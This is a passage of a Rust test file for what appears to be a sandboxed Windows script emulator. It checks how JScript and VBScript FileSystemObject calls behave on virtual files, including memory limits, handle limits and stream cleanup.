use emulator_core::{AnalysisLimits, Host, VirtualHost};
use windows_script_emulator::{
    ScriptError, ScriptHost, ScriptLanguage, ScriptResult, WindowsScriptEmulator,
};

fn host() -> VirtualHost {
    VirtualHost::new(AnalysisLimits::default())
}

#[test]
fn filesystem_object_copyfile_preserves_named_streams() {
    for (language, script) in [
        (
            ScriptLanguage::JScript,
            r#"var f = new ActiveXObject("Scripting.FileSystemObject"); f.CopyFile("C:\\source", "C:\\dest");"#,
        ),
        (
            ScriptLanguage::VBScript,
            r#"Set f = CreateObject("Scripting.FileSystemObject")
f.CopyFile "C:\source", "C:\dest""#,
        ),
    ] {
        let mut host = host();
        host.add_virtual_file(r"C:\source", b"base").unwrap();
        host.set_alternate_stream(
            r"C:\source",
            "named",
            b"stream",
            emulator_core::Engine::Runbox,
            0,
        )
        .unwrap();
        WindowsScriptEmulator::new()
            .emulate(
                script,
                language,
                ScriptHost::CScript,
                &[] as &[&str],
                &mut host,
                0,
            )
            .unwrap();
        assert_eq!(host.virtual_file(r"C:\dest"), Some(&b"base"[..]));
        assert_eq!(
            host.read_alternate_stream(r"C:\dest", "named").unwrap(),
            Some(b"stream".to_vec())
        );
    }
}

#[test]
fn custom_hosts_can_allocate_independent_virtual_file_leases() {
    let mut host = host();
    host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
    let host_read = host
        .open_virtual_file_read(r"C:\file.txt")
        .unwrap()
        .unwrap();
    let custom_read = emulator_core::VirtualReadLease::allocate().unwrap();
    assert_ne!(custom_read.handle(), host_read);
    let read_lifetime = custom_read.downgrade();
    let read_copy = custom_read.clone();
    drop(custom_read);
    assert!(read_lifetime.upgrade().is_some());
    drop(read_copy);
    assert!(read_lifetime.upgrade().is_none());
    assert!(host.close_virtual_file_handle(host_read));

    let host_write = host
        .open_virtual_file_write(r"C:\file.txt", false)
        .unwrap()
        .unwrap();
    let custom_write = emulator_core::VirtualWriteLease::allocate().unwrap();
    assert_ne!(custom_write.handle(), host_write);
    let write_lifetime = custom_write.downgrade();
    drop(custom_write);
    assert!(write_lifetime.upgrade().is_none());
    assert!(host.close_virtual_file_write_handle(host_write));
}

#[test]
fn jscript_cannot_open_readonly_file_for_writing() {
    let mut host = host();
    host.add_virtual_file(r"C:\file.txt", b"original").unwrap();
    host.set_virtual_file_attributes(
        r"C:\file.txt",
        emulator_core::VirtualFileAttributes {
            read_only: true,
            ..Default::default()
        },
    )
    .unwrap();
    for mode in [2, 8] {
        let script = format!(
            r#"var f = new ActiveXObject("Scripting.FileSystemObject"); f.OpenTextFile("C:\\file.txt", {mode});"#
        );
        assert!(matches!(
            WindowsScriptEmulator::new().emulate(
                &script,
                ScriptLanguage::JScript,
                ScriptHost::CScript,
                &[] as &[String],
                &mut host,
                0,
            ),
            Err(ScriptError::Host(emulator_core::HostError::AccessDenied))
        ));
        assert_eq!(host.virtual_file(r"C:\file.txt"), Some(&b"original"[..]));
    }
}

#[test]
fn jscript_readonly_deletion_requires_force() {
    let mut host = host();
    host.add_virtual_file(r"C:\file.txt", b"original").unwrap();
    host.set_virtual_file_attributes(
        r"C:\file.txt",
        emulator_core::VirtualFileAttributes {
            read_only: true,
            ..Default::default()
        },
    )
    .unwrap();
    let mut emulator = WindowsScriptEmulator::new();
    let script = r#"var f = new ActiveXObject("Scripting.FileSystemObject"); WScript.Echo(f.DeleteFile("C:\\file.txt"));"#;
    let result = emulator
        .emulate(
            script,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["false"]);
    assert_eq!(host.virtual_file(r"C:\file.txt"), Some(&b"original"[..]));
    let result = emulator
        .emulate(
            r#"WScript.Echo(f.DeleteFile("C:\\file.txt", true));"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["true"]);
    assert!(host.deleted_files()[0].attributes.read_only);
}

#[test]
fn text_stream_readall_accounts_for_lossy_decoding() {
    for (language, script, expected, threshold) in [
        (ScriptLanguage::JScript, r#"var f = new ActiveXObject("Scripting.FileSystemObject"); var input = f.OpenTextFile("C:\\file.txt", 1); WScript.Echo(input.ReadAll());"#, "\u{fffd}A", 6),
        (ScriptLanguage::JScript, r#"var f = new ActiveXObject("Scripting.FileSystemObject"); var input = f.OpenTextFile("C:\\file.txt", 1); WScript.Echo(input.Read(1));"#, "\u{fffd}", 5),
        (ScriptLanguage::VBScript, "Set f = CreateObject(\"Scripting.FileSystemObject\")\nSet input = f.OpenTextFile(\"C:\\file.txt\", 1)\nWScript.Echo input.ReadAll()", "\u{fffd}A", 6),
    ] {
        for succeeds in [false, true] {
            let mut host = VirtualHost::new(AnalysisLimits {
                max_accounted_memory_bytes: Some(threshold - usize::from(!succeeds)),
                ..AnalysisLimits::default()
            });
            host.add_virtual_file(r"C:\file.txt", b"\xffA").unwrap();
            let result = WindowsScriptEmulator::new().emulate(
                script, language, ScriptHost::CScript, &[] as &[&str], &mut host, 0,
            );
            if succeeds {
                assert_eq!(result.unwrap().stdout, [expected]);
            } else {
                assert!(matches!(
                    result,
                    Err(ScriptError::Host(emulator_core::HostError::MemoryLimit))
                ));
            }
            assert_eq!(host.memory_budget().unwrap().used(), 0);
        }
    }
}

#[test]
fn text_stream_readline_accounts_for_input_and_decoding() {
    for (bytes, expected, threshold) in [(&b"A\n"[..], "A", 3), (&b"\xff\n"[..], "\u{fffd}", 4)] {
        for succeeds in [false, true] {
            let mut host = VirtualHost::new(AnalysisLimits {
                max_accounted_memory_bytes: Some(threshold - usize::from(!succeeds)),
                ..AnalysisLimits::default()
            });
            host.add_virtual_file(r"C:\file.txt", bytes).unwrap();
            let result = WindowsScriptEmulator::new().emulate(
                r#"var f = new ActiveXObject("Scripting.FileSystemObject"); var input = f.OpenTextFile("C:\\file.txt", 1); WScript.Echo(input.ReadLine());"#,
                ScriptLanguage::JScript,
                ScriptHost::CScript,
                &[] as &[&str],
                &mut host,
                0,
            );
            if succeeds {
                assert_eq!(result.unwrap().stdout, [expected]);
            } else {
                assert!(matches!(
                    result,
                    Err(ScriptError::Host(emulator_core::HostError::MemoryLimit))
                ));
            }
            assert_eq!(host.memory_budget().unwrap().used(), 0);
        }
    }
}

#[test]
fn text_stream_readline_accounts_for_split_crlf() {
    let mut state = 0x1234_5678_u32;
    let mut bytes = (0..4095)
        .map(|_| {
            state ^= state << 13;
            state ^= state >> 17;
            state ^= state << 5;
            32 + u8::try_from(state % 95).unwrap()
        })
        .collect::<Vec<_>>();
    let expected = String::from_utf8(bytes.clone()).unwrap();
    bytes.extend_from_slice(b"\r\nZ");
    for succeeds in [false, true] {
        let mut host = VirtualHost::new(AnalysisLimits {
            max_accounted_memory_bytes: Some(8192 - usize::from(!succeeds)),
            ..AnalysisLimits::default()
        });
        host.add_virtual_file(r"C:\file.txt", &bytes).unwrap();
        let result = WindowsScriptEmulator::new().emulate(
            r#"var f = new ActiveXObject("Scripting.FileSystemObject"); var input = f.OpenTextFile("C:\\file.txt", 1); WScript.Echo(input.ReadLine()); WScript.Echo(input.ReadLine());"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[&str],
            &mut host,
            0,
        );
        if succeeds {
            assert_eq!(result.unwrap().stdout, [expected.as_str(), "Z"]);
        } else {
            assert!(matches!(
                result,
                Err(ScriptError::Host(emulator_core::HostError::MemoryLimit))
            ));
        }
        assert_eq!(host.memory_budget().unwrap().used(), 0);
    }
}

#[test]
fn failed_lossy_text_read_preserves_position() {
    let mut host = VirtualHost::new(AnalysisLimits {
        max_accounted_memory_bytes: Some(5),
        ..AnalysisLimits::default()
    });
    host.add_virtual_file(r"C:\file.txt", b"\xffA").unwrap();
    let mut emulator = WindowsScriptEmulator::new();
    emulator
        .emulate(
            r#"var f = new ActiveXObject("Scripting.FileSystemObject"); var input = f.OpenTextFile("C:\\file.txt", 1);"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[&str],
            &mut host,
            0,
        )
        .unwrap();
    assert!(matches!(
        emulator.emulate(
            "input.ReadAll();",
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[&str],
            &mut host,
            0,
        ),
        Err(ScriptError::Host(emulator_core::HostError::MemoryLimit))
    ));
    let result = emulator
        .emulate(
            "WScript.Echo(input.Read(1));",
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[&str],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["\u{fffd}"]);
    assert_eq!(host.memory_budget().unwrap().used(), 0);
}

#[test]
fn jscript_text_file_streams_preserve_positions() {
    let mut host = host();
    host.add_virtual_file(r"C:\test.txt", b"old").unwrap();
    let result = WindowsScriptEmulator::new()
        .emulate(
            r#"
var f = new ActiveXObject("Scripting.FileSystemObject");
var output = f.OpenTextFile("C:\\test.txt", 2);
output.Write("one");
output.WriteLine("two");
output.Close();
var input = f.OpenTextFile("C:\\test.txt", 1);
WScript.Echo(input.AtEndOfStream);
WScript.Echo(input.ReadLine());
WScript.Echo(input.AtEndOfStream);
WScript.Echo(input.ReadAll());
"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["false", "onetwo", "true", ""]);
    assert_eq!(
        host.virtual_file(r"C:\test.txt"),
        Some(b"onetwo\r\n".as_slice())
    );
}

#[test]
fn jscript_open_text_stream_survives_file_rename_between_submissions() {
    let mut host = host();
    host.add_virtual_file(r"C:\old.txt", b"first\nsecond")
        .unwrap();
    let mut emulator = WindowsScriptEmulator::new();
    let execute = |emulator: &mut WindowsScriptEmulator, host: &mut VirtualHost, source: &str| {
        emulator
            .emulate(
                source,
                ScriptLanguage::JScript,
                ScriptHost::CScript,
                &[] as &[String],
                host,
                0,
            )
            .unwrap()
    };
    let first = execute(
        &mut emulator,
        &mut host,
        r#"var f = new ActiveXObject("Scripting.FileSystemObject");
var input = f.OpenTextFile("C:\\old.txt", 1);
WScript.Echo(input.ReadLine());"#,
    );
    assert_eq!(first.stdout, ["first"]);
    assert!(host
        .move_file(
            r"C:\old.txt",
            r"C:\new.txt",
            emulator_core::Engine::Runbox,
            0
        )
        .unwrap());
    let second = execute(
        &mut emulator,
        &mut host,
        "WScript.Echo(input.AtEndOfStream); WScript.Echo(input.ReadAll()); input.Close();",
    );
    assert_eq!(second.stdout, ["false", "second"]);
}

#[test]
fn jscript_open_text_stream_reads_unlinked_file() {
    let mut host = host();
    host.add_virtual_file(r"C:\old.txt", b"first\nsecond")
        .unwrap();
    let mut emulator = WindowsScriptEmulator::new();
    let script = r#"var f = new ActiveXObject("Scripting.FileSystemObject");
var input = f.OpenTextFile("C:\\old.txt", 1);
WScript.Echo(input.ReadLine());
f.DeleteFile("C:\\old.txt");
WScript.Echo(input.AtEndOfStream);
WScript.Echo(input.ReadAll()); input.Close();"#;
    let result = emulator
        .emulate(
            script,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["first", "false", "second"]);
}

#[test]
fn dropped_text_streams_release_handle_capacity() {
    let mut host = VirtualHost::new(AnalysisLimits {
        max_open_virtual_files: 1,
        ..AnalysisLimits::default()
    });
    host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
    let open = r#"var f = new ActiveXObject("Scripting.FileSystemObject");
var input = f.OpenTextFile("C:\\file.txt", 1);"#;
    for _ in 0..3 {
        WindowsScriptEmulator::new()
            .emulate(
                open,
                ScriptLanguage::JScript,
                ScriptHost::CScript,
                &[] as &[String],
                &mut host,
                0,
            )
            .unwrap();
    }
}

#[test]
fn unreachable_text_streams_release_capacity_between_submissions() {
    let mut host = VirtualHost::new(AnalysisLimits {
        max_open_virtual_files: 1,
        ..AnalysisLimits::default()
    });
    host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
    let mut emulator = WindowsScriptEmulator::new();
    for _ in 0..3 {
        emulator
            .emulate(
                r#"var f = new ActiveXObject("Scripting.FileSystemObject");
var input = f.OpenTextFile("C:\\file.txt", 1); input = null;"#,
                ScriptLanguage::JScript,
                ScriptHost::CScript,
                &[] as &[String],
                &mut host,
                0,
            )
            .unwrap();
    }
}

#[test]
fn discarded_text_streams_release_capacity_between_top_level_statements() {
    let mut host = VirtualHost::new(AnalysisLimits {
        max_open_virtual_files: 1,
        ..AnalysisLimits::default()
    });
    host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
    let result = WindowsScriptEmulator::new()
        .emulate(
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
f.OpenTextFile("C:\\file.txt", 1);
var input = f.OpenTextFile("C:\\file.txt", 1);
input = null;
var retained = f.OpenTextFile("C:\\file.txt", 1);
WScript.Echo(retained.ReadAll()); retained.Close();"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["data"]);
}

#[test]
fn discarded_streams_are_collected_when_other_handles_fill_the_limit() {
    let mut host = VirtualHost::new(AnalysisLimits {
        max_open_virtual_files: 2,
        ..AnalysisLimits::default()
    });
    host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
    let other = host
        .open_virtual_file_read(r"C:\file.txt")
        .unwrap()
        .unwrap();
    let result = WindowsScriptEmulator::new()
        .emulate(
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
f.OpenTextFile("C:\\file.txt", 1);
var input = f.OpenTextFile("C:\\file.txt", 1);
WScript.Echo(input.ReadAll()); input.Close();"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["data"]);
    assert!(host.close_virtual_file_handle(other));
}

#[test]
fn discarded_streams_inside_a_loop_release_capacity() {
    let mut host = VirtualHost::new(AnalysisLimits {
        max_open_virtual_files: 1,
        ..AnalysisLimits::default()
    });
    host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
    let result = WindowsScriptEmulator::new()
        .emulate(
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
for (var i = 0; i < 3; i++) { f.OpenTextFile("C:\\file.txt", 1); }
var input = f.OpenTextFile("C:\\file.txt", 1);
WScript.Echo(input.ReadAll()); input.Close();"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["data"]);
}

#[test]
fn discarded_cyclic_streams_are_reclaimed_between_top_level_loop_iterations() {
    let scripts = [
        (
            ScriptLanguage::JScript,
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
for (var i = 0; i < 3; i++) {
  var a = [f.OpenTextFile("C:\\file.txt", 1)]; a.push(a); a = null;
}
var input = f.OpenTextFile("C:\\file.txt", 1);
WScript.Echo(input.ReadAll()); input.Close();"#,
        ),
        (
            ScriptLanguage::VBScript,
            r#"Set f = CreateObject("Scripting.FileSystemObject")
For i = 1 To 3
Set a = Array(f.OpenTextFile("C:\file.txt", 1))
a.push a
Set a = Nothing
Next
Set input = f.OpenTextFile("C:\file.txt", 1)
WScript.Echo input.ReadAll()
input.Close"#,
        ),
        (
            ScriptLanguage::JScript,
            r#"var f = new ActiveXObject("Scripting.FileSystemObject"); var i = 0;
while (i < 3) {
  var a = [f.OpenTextFile("C:\\file.txt", 1)]; a.push(a); a = null; i++;
}
var input = f.OpenTextFile("C:\\file.txt", 1);
WScript.Echo(input.ReadAll()); input.Close();"#,
        ),
        (
            ScriptLanguage::VBScript,
            r#"Set f = CreateObject("Scripting.FileSystemObject")
i = 0
While i < 3
Set a = Array(f.OpenTextFile("C:\file.txt", 1))
a.push a
Set a = Nothing
i = i + 1
Wend
Set input = f.OpenTextFile("C:\file.txt", 1)
WScript.Echo input.ReadAll()
input.Close"#,
        ),
    ];
    let mut failures = Vec::new();
    for (language, script) in scripts {
        let mut host = VirtualHost::new(AnalysisLimits {
            max_open_virtual_files: 1,
            ..AnalysisLimits::default()
        });
        host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
        match WindowsScriptEmulator::new().emulate(
            script,
            language,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        ) {
            Ok(result) => assert_eq!(result.stdout, ["data"], "{language:?}"),
            Err(error) => failures.push(format!("{language:?}: {error}")),
        }
    }
    assert!(failures.is_empty(), "{failures:?}");
}

#[test]
fn function_errors_restore_shadowed_arguments_between_submissions() {
    let scripts = [
        (
            ScriptLanguage::JScript,
            r#"var input = "outer"; function fail(input, missing) { while (true) {} } fail("inner", "new");"#,
            "WScript.Echo(input);",
        ),
        (
            ScriptLanguage::VBScript,
            r#"input = "outer"
Function fail(input, missing)
While True
Wend
End Function
value = fail("inner", "new")"#,
            "WScript.Echo input",
        ),
    ];
    let mut failures = Vec::new();
    for (language, failing, check) in scripts {
        let mut host = VirtualHost::new(AnalysisLimits {
            max_loop_iterations: 1,
            ..AnalysisLimits::default()
        });
        let mut emulator = WindowsScriptEmulator::new();
        assert!(matches!(
            emulator.emulate(
                failing,
                language,
                ScriptHost::CScript,
                &[] as &[String],
                &mut host,
                0,
            ),
            Err(ScriptError::LoopLimit { limit: 1 })
        ));
        let result = emulator
            .emulate(
                check,
                language,
                ScriptHost::CScript,
                &[] as &[String],
                &mut host,
                0,
            )
            .unwrap();
        if result.stdout != ["outer"] {
            failures.push(format!("{language:?}: {:?}", result.stdout));
        }
        assert!(!result.variables.contains_key("missing"));
    }
    assert!(failures.is_empty(), "{failures:?}");
}

#[test]
fn collection_loop_staging_obeys_shared_memory_budget() {
    let mut failures = Vec::new();
    for (language, script) in [
        (
            ScriptLanguage::JScript,
            r#"for (var value in ["one", "two"]) {} WScript.Echo("done");"#,
        ),
        (
            ScriptLanguage::VBScript,
            "For Each value In Array(\"one\", \"two\")\nNext\nWScript.Echo \"done\"\n",
        ),
    ] {
        let mut limited = VirtualHost::new(AnalysisLimits {
            max_accounted_memory_bytes: Some(0),
            ..AnalysisLimits::default()
        });
        let result = WindowsScriptEmulator::new().emulate(
            script,
            language,
            ScriptHost::CScript,
            &[] as &[String],
            &mut limited,
            0,
        );
        if matches!(
            result,
            Err(ScriptError::Host(emulator_core::HostError::MemoryLimit))
        ) {
            assert!(limited.snapshot().limits_reached > 0);
            assert_eq!(limited.memory_budget().unwrap().used(), 0);
        } else {
            failures.push(format!("{language:?}: {result:?}"));
        }

        let mut allowed = VirtualHost::new(AnalysisLimits {
            max_accounted_memory_bytes: Some(4096),
            ..AnalysisLimits::default()
        });
        let result = WindowsScriptEmulator::new()
            .emulate(
                script,
                language,
                ScriptHost::CScript,
                &[] as &[String],
                &mut allowed,
                0,
            )
            .unwrap();
        assert_eq!(result.stdout, ["done"], "{language:?}");
        assert_eq!(allowed.memory_budget().unwrap().used(), 0);
    }
    assert!(failures.is_empty(), "{failures:?}");
}

#[test]
fn collection_loop_bodies_reclaim_discarded_cycles() {
    let scripts = [
        (
            ScriptLanguage::JScript,
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
for (var i in [1, 2]) {
  var a = [f.OpenTextFile("C:\\file.txt", 1)]; a.push(a); a = null;
  var input = f.OpenTextFile("C:\\file.txt", 1); WScript.Echo(input.ReadAll()); input.Close();
}"#,
        ),
        (
            ScriptLanguage::VBScript,
            r#"Set f = CreateObject("Scripting.FileSystemObject")
For Each i In Array(1, 2)
Set a = Array(f.OpenTextFile("C:\file.txt", 1))
a.push a
Set a = Nothing
Set input = f.OpenTextFile("C:\file.txt", 1)
WScript.Echo input.ReadAll()
input.Close
Next"#,
        ),
    ];
    let mut failures = Vec::new();
    for (language, script) in scripts {
        let mut host = VirtualHost::new(AnalysisLimits {
            max_open_virtual_files: 1,
            ..AnalysisLimits::default()
        });
        host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
        match WindowsScriptEmulator::new().emulate(
            script,
            language,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        ) {
            Ok(result) => assert_eq!(result.stdout, ["data", "data"], "{language:?}"),
            Err(error) => failures.push(format!("{language:?}: {error}")),
        }
    }
    assert!(failures.is_empty(), "{failures:?}");
}

#[test]
fn nested_collection_loops_preserve_outer_unvisited_streams() {
    let mut host = VirtualHost::new(AnalysisLimits {
        max_open_virtual_files: 2,
        ..AnalysisLimits::default()
    });
    host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
    let result = WindowsScriptEmulator::new()
        .emulate(
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
for (var outer in [0, f.OpenTextFile("C:\\file.txt", 1)]) {
  if (outer == 0) {
    for (var inner in [1]) {
      var a = [f.OpenTextFile("C:\\file.txt", 1)]; a.push(a); a = null;
      var temporary = f.OpenTextFile("C:\\file.txt", 1); temporary.Close();
    }
  } else { WScript.Echo(outer.ReadAll()); }
}"#,
            ScriptLanguage::JScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["data"]);
}

#[test]
fn nested_script_statements_reclaim_discarded_cycles() {
    let scripts = [
        (
            ScriptLanguage::JScript,
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
if (true) {
  var a = [f.OpenTextFile("C:\\file.txt", 1)]; a.push(a); a = null;
  var input = f.OpenTextFile("C:\\file.txt", 1); WScript.Echo(input.ReadAll()); input.Close();
}"#,
        ),
        (
            ScriptLanguage::VBScript,
            r#"Set f = CreateObject("Scripting.FileSystemObject")
If True Then
Set a = Array(f.OpenTextFile("C:\file.txt", 1))
a.push a
Set a = Nothing
Set input = f.OpenTextFile("C:\file.txt", 1)
WScript.Echo input.ReadAll()
input.Close
End If"#,
        ),
    ];
    let mut failures = Vec::new();
    for (language, script) in scripts {
        let mut host = VirtualHost::new(AnalysisLimits {
            max_open_virtual_files: 1,
            ..AnalysisLimits::default()
        });
        host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
        match WindowsScriptEmulator::new().emulate(
            script,
            language,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        ) {
            Ok(result) => assert_eq!(result.stdout, ["data"], "{language:?}"),
            Err(error) => failures.push(format!("{language:?}: {error}")),
        }
    }
    assert!(failures.is_empty(), "{failures:?}");
}

#[test]
fn failed_collection_loops_release_unvisited_streams() {
    for (language, script) in [
        (
            ScriptLanguage::JScript,
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
for (var i in [1, f.OpenTextFile("C:\\file.txt", 1)]) { f.OpenTextFile("C:\\file.txt", 1); }"#,
        ),
        (
            ScriptLanguage::VBScript,
            r#"Set f = CreateObject("Scripting.FileSystemObject")
For Each i In Array(1, f.OpenTextFile("C:\file.txt", 1))
Set input = f.OpenTextFile("C:\file.txt", 1)
Next"#,
        ),
    ] {
        let mut host = VirtualHost::new(AnalysisLimits {
            max_open_virtual_files: 1,
            ..AnalysisLimits::default()
        });
        host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
        let mut emulator = WindowsScriptEmulator::new();
        assert!(emulator
            .emulate(
                script,
                language,
                ScriptHost::CScript,
                &[] as &[String],
                &mut host,
                0,
            )
            .is_err());
        let handle = host
            .open_virtual_file_read(r"C:\file.txt")
            .unwrap()
            .unwrap();
        assert!(host.close_virtual_file_handle(handle), "{language:?}");
    }
}

#[test]
fn failed_collection_loop_restores_nested_collection_safety() {
    let scripts = [
        (
            ScriptLanguage::JScript,
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
for (var i in [1]) { f.OpenTextFile("C:\\file.txt", 1); }"#,
            r#"if (true) {
  var a = [f.OpenTextFile("C:\\file.txt", 1)]; a.push(a); a = null;
  var input = f.OpenTextFile("C:\\file.txt", 1); WScript.Echo(input.ReadAll()); input.Close();
}"#,
        ),
        (
            ScriptLanguage::VBScript,
            r#"Set f = CreateObject("Scripting.FileSystemObject")
For Each i In Array(1)
Set input = f.OpenTextFile("C:\file.txt", 1)
Next"#,
            r#"If True Then
Set a = Array(f.OpenTextFile("C:\file.txt", 1))
a.push a
Set a = Nothing
Set input = f.OpenTextFile("C:\file.txt", 1)
WScript.Echo input.ReadAll()
input.Close
End If"#,
        ),
    ];
    for (language, failing, succeeding) in scripts {
        let mut emulator = WindowsScriptEmulator::new();
        let mut limited = VirtualHost::new(AnalysisLimits {
            max_open_virtual_files: 0,
            ..AnalysisLimits::default()
        });
        limited.add_virtual_file(r"C:\file.txt", b"data").unwrap();
        assert!(emulator
            .emulate(
                failing,
                language,
                ScriptHost::CScript,
                &[] as &[String],
                &mut limited,
                0,
            )
            .is_err());
        let mut host = VirtualHost::new(AnalysisLimits {
            max_open_virtual_files: 1,
            ..AnalysisLimits::default()
        });
        host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
        let result = emulator
            .emulate(
                succeeding,
                language,
                ScriptHost::CScript,
                &[] as &[String],
                &mut host,
                0,
            )
            .unwrap();
        assert_eq!(result.stdout, ["data"], "{language:?}");
    }
}

#[test]
fn discarded_cyclic_streams_are_reclaimed_between_collection_iterations() {
    let scripts = [
        (
            ScriptLanguage::JScript,
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
for (var i in [1, 2, 3]) {
  var a = [f.OpenTextFile("C:\\file.txt", 1)]; a.push(a); a = null;
}
var input = f.OpenTextFile("C:\\file.txt", 1);
WScript.Echo(input.ReadAll()); input.Close();"#,
        ),
        (
            ScriptLanguage::VBScript,
            r#"Set f = CreateObject("Scripting.FileSystemObject")
For Each i In Array(1, 2, 3)
Set a = Array(f.OpenTextFile("C:\file.txt", 1))
a.push a
Set a = Nothing
Next
Set input = f.OpenTextFile("C:\file.txt", 1)
WScript.Echo input.ReadAll()
input.Close"#,
        ),
    ];
    let mut failures = Vec::new();
    for (language, script) in scripts {
        let mut host = VirtualHost::new(AnalysisLimits {
            max_open_virtual_files: 1,
            ..AnalysisLimits::default()
        });
        host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
        match WindowsScriptEmulator::new().emulate(
            script,
            language,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        ) {
            Ok(result) => assert_eq!(result.stdout, ["data"], "{language:?}"),
            Err(error) => failures.push(format!("{language:?}: {error}")),
        }
    }
    assert!(failures.is_empty(), "{failures:?}");
}

#[test]
fn collection_loops_preserve_unvisited_streams() {
    for (language, script) in [
        (
            ScriptLanguage::JScript,
            r#"var f = new ActiveXObject("Scripting.FileSystemObject");
for (var input in [f.OpenTextFile("C:\\file.txt", 1), f.OpenTextFile("C:\\file.txt", 1)]) {
  WScript.Echo(input.ReadAll());
}"#,
        ),
        (
            ScriptLanguage::VBScript,
            r#"Set f = CreateObject("Scripting.FileSystemObject")
For Each input In Array(f.OpenTextFile("C:\file.txt", 1), f.OpenTextFile("C:\file.txt", 1))
WScript.Echo input.ReadAll()
Next"#,
        ),
    ] {
        let mut host = VirtualHost::new(AnalysisLimits {
            max_open_virtual_files: 2,
            ..AnalysisLimits::default()
        });
        host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
        let result = WindowsScriptEmulator::new()
            .emulate(
                script,
                language,
                ScriptHost::CScript,
                &[] as &[String],
                &mut host,
                0,
            )
            .unwrap();
        assert_eq!(result.stdout, ["data", "data"], "{language:?}");
    }
}

#[test]
fn collection_loops_release_past_iteration_values() {
    for (language, script) in [
        (
            ScriptLanguage::JScript,
            r#"var f = new ActiveXObject("Scripting.FileSystemObject"); var n = 0;
for (var input in [f.OpenTextFile("C:\\file.txt", 1), f.OpenTextFile("C:\\file.txt", 1)]) {
  n++; if (n == 2) { var extra = f.OpenTextFile("C:\\file.txt", 1); WScript.Echo(extra.ReadAll()); }
}"#,
        ),
        (
            ScriptLanguage::VBScript,
            r#"Set f = CreateObject("Scripting.FileSystemObject")
n = 0
For Each input In Array(f.OpenTextFile("C:\file.txt", 1), f.OpenTextFile("C:\file.txt", 1))
n = n + 1
If n = 2 Then
Set extra = f.OpenTextFile("C:\file.txt", 1)
WScript.Echo extra.ReadAll()
End If
Next"#,
        ),
    ] {
        let mut host = VirtualHost::new(AnalysisLimits {
            max_open_virtual_files: 2,
            ..AnalysisLimits::default()
        });
        host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
        let result = WindowsScriptEmulator::new()
            .emulate(
                script,
                language,
                ScriptHost::CScript,
                &[] as &[String],
                &mut host,
                0,
            )
            .unwrap();
        assert_eq!(result.stdout, ["data"], "{language:?}");
    }
}

#[test]
fn vbscript_reclaims_discarded_cyclic_streams_between_statements() {
    let mut host = VirtualHost::new(AnalysisLimits {
        max_open_virtual_files: 1,
        ..AnalysisLimits::default()
    });
    host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
    let result = WindowsScriptEmulator::new()
        .emulate(
            r#"Set f = CreateObject("Scripting.FileSystemObject")
Set values = Array(f.OpenTextFile("C:\file.txt", 1))
values.push values
Set values = Nothing
Set input = f.OpenTextFile("C:\file.txt", 1)
WScript.Echo input.ReadAll()
input.Close"#,
            ScriptLanguage::VBScript,
            ScriptHost::CScript,
            &[] as &[String],
            &mut host,
            0,
        )
        .unwrap();
    assert_eq!(result.stdout, ["data"]);
}

#[test]
fn vbscript_collection_preserves_streams_shadowed_by_function_arguments() {
    let mut host = VirtualHost::new(AnalysisLimits {
        max_open_virtual_files: 1,
        ..AnalysisLimits::default()
    });
    host.add_virtual_file(r"C:\file.txt", b"data").unwrap();
    let result = WindowsScriptEmulator::new()
        .emulate(
            r#"Function Other(input)
  Other = 1
End Function
Set f = CreateObject("Scripting.FileSystemObject")
Set input = f.OpenTextFile("C:\file.txt", 1)
value = Other(Nothing)
WScript.Echo input.ReadAll()
input.Close"#,
